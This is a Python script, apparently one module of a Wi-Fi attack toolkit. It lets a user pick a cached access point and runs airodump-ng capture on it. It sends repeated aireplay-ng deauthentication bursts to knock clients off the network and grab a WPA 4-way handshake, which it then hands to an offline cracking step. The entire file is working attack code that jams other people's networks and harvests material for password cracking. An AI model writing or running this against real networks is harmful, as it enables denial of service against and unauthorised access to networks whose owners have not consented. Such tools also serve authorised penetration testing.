#!/usr/bin/env python3
import os
import sys
import time
import subprocess
import json
from rich.console import Console
from rich.panel import Panel
from rich.prompt import IntPrompt
from utils import run, check_root, is_monitor_active, console, CAPTURE_DIR, verify_handshake

def get_monitor_interface():
    retcode, out, _ = run(["iw", "dev"], suppress_errors=True)
    if retcode == 0:
        for line in out.splitlines():
            if "Interface" in line:
                iface = line.split()[1]
                if iface.endswith('mon') or is_monitor_active(iface):
                    return iface
    return None

def main():
    check_root()
    
    mon = get_monitor_interface()
    if not mon:
        console.print("[red]No monitor interface active. Enable it first (Option 1).[/red]")
        sys.exit(1)
    
    # Check for cached targets
    targets_file = "/tmp/firefly_last_targets.json"
    if not os.path.exists(targets_file):
        console.print("[red]No target data found. Run Step 3a: Target Discovery first.[/red]")
        sys.exit(1)
    
    with open(targets_file, 'r') as jf:
        targets = json.load(jf)
    
    if not targets:
        console.print("[red]No target data found.[/red]")
        sys.exit(1)

    console.print("\n[bold]Cached Access Points:[/bold]")
    for i, ap in enumerate(targets):
        console.print(f"{i+1}. BSSID: [cyan]{ap['bssid']}[/cyan], ESSID: [green]{ap['essid']}[/green], Ch: [yellow]{ap['channel']}[/yellow], Pwr: {ap['power']}")
    
    target_choice = IntPrompt.ask("Select AP by number", choices=[str(i+1) for i in range(len(targets))])
    selected_ap = targets[int(target_choice)-1]

    bssid = selected_ap['bssid']
    channel = selected_ap['channel']
    essid = selected_ap['essid']
    
    console.print(Panel(f"[bold green]Attacking Target: {essid} ({bssid}) on Ch {channel}[/bold green]"))
    
    # Setup capture file
    prefix = os.path.join(CAPTURE_DIR, f"capture_{int(time.time())}")
    cap_file = f"{prefix}-01.cap"

    # Step Step 1: Start airodump-ng in a background process
    console.print("[cyan]Step 1: Launching airodump-ng in background...[/cyan]")
    # We redirect stdout/stderr to files but we can't see it easily.
    # Alternatively, we can use screen or tmux, but let's keep it simple with subprocess.
    # We want the user to see it ideally. Maybe we launch it in its own terminal window?
    # No, we want TUI. Let's just run it and periodically check.
    
    # We use airodump-ng with --bssid and --channel
    capture_proc = subprocess.Popen([
        "airodump-ng", "-c", str(channel), "--bssid", bssid, 
        "--write", prefix, mon
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    try:
        max_retries = 5
        for retry in range(1, max_retries + 1):
            console.print(f"\n[bold yellow]Attempt {retry} of {max_retries}:[/bold yellow]")
            
            # Send deauth
            console.print(f"[red]Sending deauthentication packets (15)...[/red]")
            run(["aireplay-ng", "-0", "15", "-a", bssid, mon], timeout=30, suppress_errors=True)
            
            # Wait and check for handshake
            with console.status(f"[cyan]Waiting for handshake... (30s)[/cyan]", spinner="dots"):
                for _ in range(30):
                    time.sleep(1)
                    if verify_handshake(cap_file, bssid):
                        console.print(Panel(f"[bold green]SUCCESS: 4-Way Handshake Captured for {essid}![/bold green]"))
                        capture_proc.terminate()
                        
                        # Move to cracking step automatically maybe? 
                        # Or just tell the user.
                        console.print(f"[green]Capture saved to: {cap_file}[/green]")
                        
                        # Suggest cracking
                        console.print("\n[bold cyan]Next Step: Offline Crack Handshake (Option 4)[/bold cyan]")
                        return # Exit early on success
            
            console.print(f"[yellow]Attempt {retry} failed. No handshake found yet.[/yellow]")
            if retry < max_retries:
                 console.print("[yellow]Retrying deauth...[/yellow]")
            else:
                 console.print("[bold red]All retry attempts failed to capture a handshake.[/bold red]")
                 console.print("[italic]Suggestions: Ensure a client is active on the network, or try again later.[/italic]")

    except KeyboardInterrupt:
        console.print("\n[red]Attack interrupted by user.[/red]")
    finally:
        capture_proc.terminate()
        capture_proc.wait()
        if os.path.exists(cap_file) and os.path.getsize(cap_file) > 0:
             # Final check just in case
             if verify_handshake(cap_file, bssid):
                  console.print(Panel(f"[bold green]SUCCESS: Handshake was found in the final check![/bold green]"))
             else:
                  console.print(f"[yellow]Capture session ended. Final file: {cap_file}[/yellow]")

if __name__ == "__main__":
    main()
